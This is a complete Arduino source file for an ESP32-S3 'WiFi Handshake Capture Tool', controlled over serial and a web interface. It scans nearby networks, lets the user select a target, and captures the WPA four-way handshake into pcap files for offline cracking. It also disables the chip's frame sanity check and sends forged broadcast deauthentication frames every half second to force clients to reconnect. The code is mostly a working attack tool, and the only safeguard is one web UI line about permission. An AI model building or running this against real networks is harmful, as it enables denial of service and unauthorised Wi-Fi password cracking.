#include <Arduino.h>
#include <WiFi.h>
#include "esp_wifi.h"
#include <SPIFFS.h>
#include <WebServer.h>
#include <Adafruit_NeoPixel.h>

// Bypass ESP32 frame sanity check
extern "C" int ieee80211_raw_frame_sanity_check(int32_t arg, int32_t arg2, int32_t arg3) {
  return 0;
}

// PCAP structures
typedef struct {
  uint32_t magic_number;
  uint16_t version_major;
  uint16_t version_minor;
  int32_t  thiszone;
  uint32_t sigfigs;
  uint32_t snaplen;
  uint32_t network;
} __attribute__((packed)) pcap_global_header_t;

typedef struct {
  uint32_t ts_sec;
  uint32_t ts_usec;
  uint32_t incl_len;
  uint32_t orig_len;
} __attribute__((packed)) pcap_record_header_t;

// Network structure
typedef struct {
  String ssid;
  uint8_t bssid[6];
  int ch;
  int rssi;
  String encryption;
} Network;

// Global variables
const int NETWORK_MAX = 64;
Network networks[NETWORK_MAX];
Network target;
uint8_t* pcap_buffer = nullptr;
size_t pcap_size = 0;
bool handshake_captured = false;
bool beacon_captured = false;
uint8_t eapol_count = 0;
bool with_deauth = false;
bool is_capturing = false;
bool is_scanning = false;
unsigned long last_scan = 0;
const unsigned long SCAN_INTERVAL_MS = 5000; // background scan interval when idle

WebServer server(80);
const char* ap_ssid = "HandshakeCapture";
const char* ap_password = "capture123";

// On-board RGB (Lonely Binary ESP32-S3: addressable LED on IO48)
const int LED_PIN = 48;
const int LED_COUNT = 1;
Adafruit_NeoPixel rgb(LED_COUNT, LED_PIN, NEO_GRB + NEO_KHZ800);

enum LedMode { LED_IDLE, LED_CAPTURE, LED_CELEBRATE };
LedMode led_mode = LED_IDLE;
unsigned long led_last_toggle = 0;
bool led_on = false;
unsigned long celebrate_until = 0;
uint8_t rainbow_offset = 0;
bool led_flash_active = false;
unsigned long led_flash_until = 0;
uint32_t led_flash_color = 0;

void scanNetworks();
void listNetworks();
void selectTarget();
void startCapture(bool deauth);
void stopCapture();
void saveHandshake();
void promiscuousRxCallback(void* buf, wifi_promiscuous_pkt_type_t type);
void pcapInit();
void pcapAppend(const uint8_t* frame, size_t len);
void sendDeauth();
void startWebServer();
void handleRoot();
void handleDownload();
void handleListFiles();
void handleUI();
void handleScan();
void handleSelect();
void handleStart();
void handleStop();
void handleStatus();
void sendSimpleJson(const String& key, const String& value, int code = 200);
void sendError(const String& msg, int code = 400);
void handleRestart();
void printHelp();
void setupLed();
void updateLed();
void startCelebration();
void setLedColor(uint8_t r, uint8_t g, uint8_t b);
void flashLed(uint32_t color, unsigned long duration_ms);
uint32_t wheel(byte pos);

void setup() {
  Serial.begin(115200);
  
  setupLed();
  scanNetworks(); // initial scan
  
  // Initialize SPIFFS
  if (!SPIFFS.begin(true)) {
    Serial.println("Failed to mount SPIFFS");
    while(1) delay(1000);
  }

  // Start WiFi in AP mode
  WiFi.softAP(ap_ssid, ap_password);
  Serial.print("AP IP address: ");
  Serial.println(WiFi.softAPIP());

  // Set WiFi mode and enable promiscuous mode
  WiFi.mode(WIFI_AP_STA);
  esp_wifi_set_promiscuous(true);
  esp_wifi_set_promiscuous_rx_cb(promiscuousRxCallback);
  
  // Start web server
  startWebServer();
  
  Serial.println("\nWiFi Handshake Capture Tool");
  Serial.println("--------------------------");
  printHelp();
}

void loop() {
  server.handleClient();
  updateLed();
  
  // Background auto-scan when idle
  if (!is_capturing && !is_scanning && millis() - last_scan > SCAN_INTERVAL_MS) {
    scanNetworks();
  }
  
  if (Serial.available()) {
    String input = Serial.readStringUntil('\n');
    input.trim();
    
    if (input == "1") {
      scanNetworks();
    } 
    else if (input == "2") {
      listNetworks();
    } 
    else if (input == "3") {
      selectTarget();
    } 
    else if (input == "4") {
      startCapture(true);
    } 
    else if (input == "5") {
      startCapture(false);
    } 
    else if (input == "6") {
      stopCapture();
    } 
    else if (input == "7") {
      handleListFiles();
    } 
    else if (input == "8") {
      printHelp();
    } 
    else if (input == "9") {
      Serial.println("Restarting...");
      ESP.restart();
    } 
    else {
      Serial.println("Invalid command. Type '8' for help.");
    }
  }

  // Send deauth periodically if enabled and capturing
  static unsigned long last_deauth = 0;
  if (is_capturing && with_deauth && millis() - last_deauth > 500) {
    sendDeauth();
    last_deauth = millis();
  }
}

void printHelp() {
  Serial.println("\nCommands:");
  Serial.println("1 - Scan networks");
  Serial.println("2 - List scanned networks");
  Serial.println("3 - Select target by ID");
  Serial.println("4 - Start capture with deauth");
  Serial.println("5 - Start capture without deauth");
  Serial.println("6 - Stop capture");
  Serial.println("7 - List captured files");
  Serial.println("8 - Show this help");
  Serial.println("9 - Restart device");
  Serial.println("\nWeb Interface:");
  Serial.print("http://");
  Serial.print(WiFi.softAPIP());
  Serial.println("/list");
}

void scanNetworks() {
  if (is_capturing) return; // avoid interrupting capture
  is_scanning = true;
  last_scan = millis();
  Serial.println("\nScanning networks...");
  WiFi.scanDelete();
  
  // Perform the scan using the same method as network_scan.cpp
  int n = WiFi.scanNetworks(false, true); // Async scan, hidden networks
  
  if (n <= 0) {
    Serial.println(n == 0 ? "No networks found" : "Scan error");
    is_scanning = false;
    return;
  }

  // Clear previous scan results
  memset(networks, 0, sizeof(networks));

  for (int i = 0; i < min(n, NETWORK_MAX); i++) {
    String ssid = WiFi.SSID(i);
    
    // Handle hidden networks
    if (ssid.isEmpty()) {
      networks[i].ssid = "<HIDDEN>";
    } else {
      networks[i].ssid = ssid;
    }
    
    memcpy(networks[i].bssid, WiFi.BSSID(i), 6);
    networks[i].ch = WiFi.channel(i);
    networks[i].rssi = WiFi.RSSI(i);
    
    // Add encryption type information
    wifi_auth_mode_t encryption = WiFi.encryptionType(i);
    if (encryption == WIFI_AUTH_OPEN) networks[i].encryption = "Open";
    else if (encryption == WIFI_AUTH_WEP) networks[i].encryption = "WEP";
    else if (encryption == WIFI_AUTH_WPA_PSK) networks[i].encryption = "WPA";
    else if (encryption == WIFI_AUTH_WPA2_PSK) networks[i].encryption = "WPA2";
    else if (encryption == WIFI_AUTH_WPA_WPA2_PSK) networks[i].encryption = "WPA/WPA2";
    else if (encryption == WIFI_AUTH_WPA2_ENTERPRISE) networks[i].encryption = "WPA2 Enterprise";
    else networks[i].encryption = "Unknown";
  }
  
  Serial.printf("Found %d networks\n", n);
  is_scanning = false;
  if (!is_capturing) {
    flashLed(rgb.Color(0, 64, 0), 150); // quick green blink on each scan
  }
}

void listNetworks() {
  Serial.println("\nScanned Networks:");
  Serial.println("ID | SSID             | BSSID           | CH | RSSI  | Encryption");
  Serial.println("---------------------------------------------------------------");
  
  for (int i = 0; i < NETWORK_MAX; i++) {
    if (networks[i].ssid == "") continue;
    
    char bssidStr[18];
    snprintf(bssidStr, sizeof(bssidStr), "%02X:%02X:%02X:%02X:%02X:%02X",
             networks[i].bssid[0], networks[i].bssid[1], networks[i].bssid[2],
             networks[i].bssid[3], networks[i].bssid[4], networks[i].bssid[5]);
    
    Serial.printf("%2d | %-16s | %s | %2d | %5d | %s\n", 
                 i, networks[i].ssid.c_str(), bssidStr, 
                 networks[i].ch, networks[i].rssi, networks[i].encryption.c_str());
  }
}

void selectTarget() {
  listNetworks();
  Serial.print("\nEnter network ID to target: ");
  
  while (!Serial.available()) delay(100);
  int id = Serial.parseInt();
  
  if (id >= 0 && id < NETWORK_MAX && networks[id].ssid != "") {
    target = networks[id];
    Serial.printf("\nSelected target: %s (%02X:%02X:%02X:%02X:%02X:%02X) on channel %d\n",
                 target.ssid.c_str(), target.bssid[0], target.bssid[1], 
                 target.bssid[2], target.bssid[3], target.bssid[4], 
                 target.bssid[5], target.ch);
  } else {
    Serial.println("Invalid selection");
  }
}

void startCapture(bool deauth) {
  if (target.ssid == "") {
    Serial.println("No target selected");
    return;
  }

  if (is_capturing) {
    Serial.println("Already capturing. Stop first.");
    return;
  }

  Serial.printf("\nStarting handshake capture for %s...\n", target.ssid.c_str());
  Serial.println(deauth ? "With deauthentication" : "Without deauthentication");
  
  pcapInit();
  handshake_captured = false;
  beacon_captured = false;
  eapol_count = 0;
  with_deauth = deauth;
  is_capturing = true;
  led_mode = LED_CAPTURE;
  
  // Set to target channel
  esp_wifi_set_channel(target.ch, WIFI_SECOND_CHAN_NONE);
}

void stopCapture() {
  if (!is_capturing) {
    Serial.println("Not currently capturing");
    return;
  }

  if (pcap_size > 0) {
    saveHandshake();
  } else {
    Serial.println("No handshake captured");
  }

  is_capturing = false;
  if (handshake_captured) {
    startCelebration();
  } else {
    led_mode = LED_IDLE;
    setLedColor(0, 0, 0);
  }
}

void saveHandshake() {
  // Create filename with timestamp
  String timestamp = String(millis() / 1000);
  String filename = "/handshake_" + target.ssid + "_" + timestamp + ".pcap";
  filename.replace(" ", "_"); // Remove spaces from filename
  
  File file = SPIFFS.open(filename, FILE_WRITE);
  if (!file) {
    Serial.println("Failed to create file");
    return;
  }
  
  if (file.write(pcap_buffer, pcap_size) == pcap_size) {
    Serial.printf("Handshake saved to %s (%d bytes)\n", filename.c_str(), pcap_size);
  } else {
    Serial.println("Error writing file");
  }
  
  file.close();
  
  // Clean up
  free(pcap_buffer);
  pcap_buffer = nullptr;
  pcap_size = 0;
}

void promiscuousRxCallback(void* buf, wifi_promiscuous_pkt_type_t type) {
  if (!is_capturing) return;

  wifi_promiscuous_pkt_t* pkt = (wifi_promiscuous_pkt_t*)buf;
  uint8_t* payload = pkt->payload;
  uint16_t len = pkt->rx_ctrl.sig_len;

  if (len < 36) return;

  uint8_t frame_type = payload[0];
  bool is_beacon = frame_type == 0x80;

  // Capture beacon frame
  if (is_beacon && !beacon_captured && memcmp(&payload[10], target.bssid, 6) == 0) {
    Serial.println("Captured beacon frame");
    beacon_captured = true;
    pcapAppend(payload, len);
    return;
  }

  // Capture EAPOL frames (handshake)
  if ((frame_type == 0x08 || frame_type == 0x88) &&
     (memcmp(&payload[10], target.bssid, 6) == 0 || memcmp(&payload[4], target.bssid, 6) == 0)) {
    
    uint16_t ethertype = (payload[32] << 8) | payload[33];
    if (ethertype == 0x888E) { // EAPOL
      eapol_count++;
      Serial.printf("Captured EAPOL frame %d/4\n", eapol_count);
      pcapAppend(payload, len);

      if (eapol_count >= 4) {
        handshake_captured = true;
        Serial.println("Complete handshake captured!");
        stopCapture();
      }
    }
  }
}

void pcapInit() {
  free(pcap_buffer);
  pcap_size = sizeof(pcap_global_header_t);
  pcap_buffer = (uint8_t*)malloc(pcap_size);

  pcap_global_header_t header = {
    .magic_number = 0xa1b2c3d4,
    .version_major = 2,
    .version_minor = 4,
    .thiszone = 0,
    .sigfigs = 0,
    .snaplen = 65535,
    .network = 105 // LINKTYPE_IEEE802_11
  };
  memcpy(pcap_buffer, &header, sizeof(header));
}

void pcapAppend(const uint8_t* frame, size_t len) {
  if (!frame || len == 0) return;

  pcap_record_header_t rec = {
    .ts_sec = millis() / 1000,
    .ts_usec = (millis() % 1000) * 1000,
    .incl_len = len,
    .orig_len = len
  };

  uint8_t* new_buf = (uint8_t*)realloc(pcap_buffer, pcap_size + sizeof(rec) + len);
  if (!new_buf) return;

  memcpy(new_buf + pcap_size, &rec, sizeof(rec));
  memcpy(new_buf + pcap_size + sizeof(rec), frame, len);

  pcap_buffer = new_buf;
  pcap_size += sizeof(rec) + len;
}

void sendDeauth() {
  uint8_t deauth_packet[26] = {
    0xC0, 0x00, 0x00, 0x00, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x01, 0x00
  };

  // Set BSSID in packet
  memcpy(&deauth_packet[10], target.bssid, 6);
  memcpy(&deauth_packet[16], target.bssid, 6);

  // Send packet
  esp_wifi_80211_tx(WIFI_IF_STA, deauth_packet, sizeof(deauth_packet), false);
  Serial.println("Sent deauth packet");
}

void startWebServer() {
  server.on("/", handleRoot);
  server.on("/ui", handleUI);
  server.on("/download", handleDownload);
  server.on("/list", handleListFiles);
  server.on("/scan", handleScan);
  server.on("/select", handleSelect);
  server.on("/start", handleStart);
  server.on("/stop", handleStop);
  server.on("/status", handleStatus);
  server.on("/restart", handleRestart);
  server.begin();
}

void handleRoot() {
  server.send(200, "text/html", 
    "<h1>WiFi Handshake Capture Tool</h1>"
    "<p><a href='/list'>View captured handshakes</a></p>"
    "<p>Serial commands:</p>"
    "<pre>1 - Scan networks\n2 - List networks\n3 - Select target\n4 - Capture with deauth\n5 - Capture without deauth\n6 - Stop capture\n7 - List files\n8 - Help\n9 - Restart</pre>");
}

void handleListFiles() {
  String html = "<h1>Captured Handshakes</h1><ul>";
  
  File root = SPIFFS.open("/");
  File file = root.openNextFile();
  
  while(file) {
    if(String(file.name()).endsWith(".pcap")) {
      html += "<li><a href='/download?file=" + String(file.name()) + "'>" + String(file.name()) + "</a> (" + String(file.size()) + " bytes)</li>";
    }
    file = root.openNextFile();
  }
  
  html += "</ul>";
  server.send(200, "text/html", html);
}

void handleDownload() {
  if(!server.hasArg("file")) {
    server.send(400, "text/plain", "Missing file parameter");
    return;
  }
  
  String filename = server.arg("file");
  if(!SPIFFS.exists(filename)) {
    server.send(404, "text/plain", "File not found");
    return;
  }
  
  File file = SPIFFS.open(filename, "r");
  if(!file) {
    server.send(500, "text/plain", "Failed to open file");
    return;
  }
  
  server.sendHeader("Content-Type", "application/octet-stream");
  server.sendHeader("Content-Disposition", "attachment; filename=" + filename.substring(filename.lastIndexOf('/')+1));
  server.streamFile(file, "application/octet-stream");
  file.close();
}

void handleUI() {
  String targetStr = target.ssid == "" ? "None" : target.ssid + " (" +
    String(target.bssid[0], HEX) + ":" + String(target.bssid[1], HEX) + ":" +
    String(target.bssid[2], HEX) + ":" + String(target.bssid[3], HEX) + ":" +
    String(target.bssid[4], HEX) + ":" + String(target.bssid[5], HEX) + ")";

  String html = "<!DOCTYPE html><html><head><meta name='viewport' content='width=device-width,initial-scale=1'>"
    "<style>body{font-family:Arial;margin:16px;background:#0b1220;color:#e6e6e6;}h1,h2{color:#8deaff;}button{padding:10px 16px;margin:4px 0;border:0;border-radius:6px;background:#2d89ef;color:#fff;font-weight:600;}button.warn{background:#e67e22;}button.danger{background:#e74c3c;}section{margin-bottom:18px;padding:12px;border:1px solid #22304a;border-radius:8px;background:rgba(255,255,255,0.03);}code{background:#111826;padding:2px 6px;border-radius:4px;}ul{padding-left:18px;list-style:none;}li{margin:4px 0;}a{color:#8deaff;}</style>"
    "<script>async function act(url){const r=await fetch(url);const t=await r.text();alert(t);location.reload();}</script>"
    "</head><body>";
  html += "<h1>Handshake Capture</h1>";

  html += "<section><h2>Controls</h2>"
          "<button onclick=\"act('/start?deauth=1')\">Start Capture (deauth)</button><br>"
          "<button onclick=\"act('/start?deauth=0')\">Start Capture (passive)</button><br>"
          "<button class='warn' onclick=\"act('/stop')\">Stop Capture</button><br>"
          "<button class='danger' onclick=\"act('/restart')\">Restart ESP</button>"
          "</section>";

  html += "<section><h2>Status</h2>";
  html += "<div>Capturing: " + String(is_capturing ? "Yes" : "No") + "</div>";
  html += "<div>Handshake frames: " + String(eapol_count) + "/4</div>";
  html += "<div>Auto-scan: every " + String(SCAN_INTERVAL_MS / 1000) + "s when idle</div>";
  html += "<div>Target: " + targetStr + "</div>";
  html += "<div>Files: <a href='/list'>View/Download</a></div>";
  html += "</section>";

  html += "<section><h2>Networks (auto scan)</h2><div style='max-height:70vh;overflow:auto;'><ul>";
  for (int i = 0; i < NETWORK_MAX; i++) {
    if (networks[i].ssid == "") continue;
    char bssidStr[18];
    snprintf(bssidStr, sizeof(bssidStr), "%02X:%02X:%02X:%02X:%02X:%02X",
             networks[i].bssid[0], networks[i].bssid[1], networks[i].bssid[2],
             networks[i].bssid[3], networks[i].bssid[4], networks[i].bssid[5]);
    html += "<li><b>" + String(i) + ".</b> " + networks[i].ssid +
      " (CH " + String(networks[i].ch) + ", RSSI " + String(networks[i].rssi) +
      ", " + networks[i].encryption + ", " + bssidStr + ") "
      "<button onclick=\"act('/select?id=" + String(i) + "')\">Select</button></li>";
  }
  html += "</ul></div></section>";

  html += "<p><small>Use only on networks you own or have written permission to test.</small></p>";
  html += "</body></html>";
  server.send(200, "text/html", html);
}

void handleScan() {
  scanNetworks();
  sendSimpleJson("result", "scan_complete");
}

void handleSelect() {
  if (!server.hasArg("id")) {
    sendError("Missing id");
    return;
  }
  int id = server.arg("id").toInt();
  if (id >= 0 && id < NETWORK_MAX && networks[id].ssid != "") {
    target = networks[id];
    sendSimpleJson("target", target.ssid);
  } else {
    sendError("Invalid id");
  }
}

void handleStart() {
  bool deauth = server.hasArg("deauth") && server.arg("deauth") != "0";
  startCapture(deauth);
  sendSimpleJson("capture", "started");
}

void handleStop() {
  stopCapture();
  sendSimpleJson("capture", "stopped");
}

void handleStatus() {
  String json = "{";
  json += "\"capturing\":" + String(is_capturing ? "true" : "false") + ",";
  json += "\"handshake_frames\":" + String(eapol_count) + ",";
  json += "\"target\":\"" + target.ssid + "\"";
  json += "}";
  server.send(200, "application/json", json);
}

void sendSimpleJson(const String& key, const String& value, int code) {
  server.send(code, "application/json", "{\"" + key + "\":\"" + value + "\"}");
}

void sendError(const String& msg, int code) {
  sendSimpleJson("error", msg, code);
}

void handleRestart() {
  server.send(200, "application/json", "{\"restart\":\"now\"}");
  delay(250);
  ESP.restart();
}

void setupLed() {
  rgb.begin();
  rgb.setBrightness(64); // moderate brightness
  rgb.show();            // clear
}

void updateLed() {
  unsigned long now = millis();

  // Short flash override (e.g., after scan)
  if (led_flash_active) {
    if (now < led_flash_until) {
      rgb.setPixelColor(0, led_flash_color);
      rgb.show();
      return;
    } else {
      led_flash_active = false;
    }
  }

  // Celebration: fast rainbow spin
  if (led_mode == LED_CELEBRATE) {
    if (now >= celebrate_until) {
      led_mode = LED_IDLE;
      setLedColor(0, 0, 0);
      return;
    }
    rainbow_offset++;
    rgb.setPixelColor(0, wheel(rainbow_offset));
    rgb.show();
    return;
  }

  // Capture blinking: pulse teal-ish
  if (led_mode == LED_CAPTURE && is_capturing) {
    if (now - led_last_toggle > 250) {
      led_last_toggle = now;
      led_on = !led_on;
      if (led_on) setLedColor(0, 64, 48);
      else setLedColor(0, 0, 0);
    }
    return;
  }

  // Idle: dim amber to show alive
  if (led_mode == LED_IDLE) {
    setLedColor(24, 4, 0);
  }
}

void startCelebration() {
  celebrate_until = millis() + 10000; // 10 seconds
  led_mode = LED_CELEBRATE;
}

void setLedColor(uint8_t r, uint8_t g, uint8_t b) {
  rgb.setPixelColor(0, rgb.Color(r, g, b));
  rgb.show();
}

void flashLed(uint32_t color, unsigned long duration_ms) {
  led_flash_active = true;
  led_flash_color = color;
  led_flash_until = millis() + duration_ms;
}

uint32_t wheel(byte pos) {
  pos = 255 - pos;
  if(pos < 85) {
    return rgb.Color(255 - pos * 3, 0, pos * 3);
  }
  if(pos < 170) {
    pos -= 85;
    return rgb.Color(0, pos * 3, 255 - pos * 3);
  }
  pos -= 170;
  return rgb.Color(pos * 3, 255 - pos * 3, 0);
}
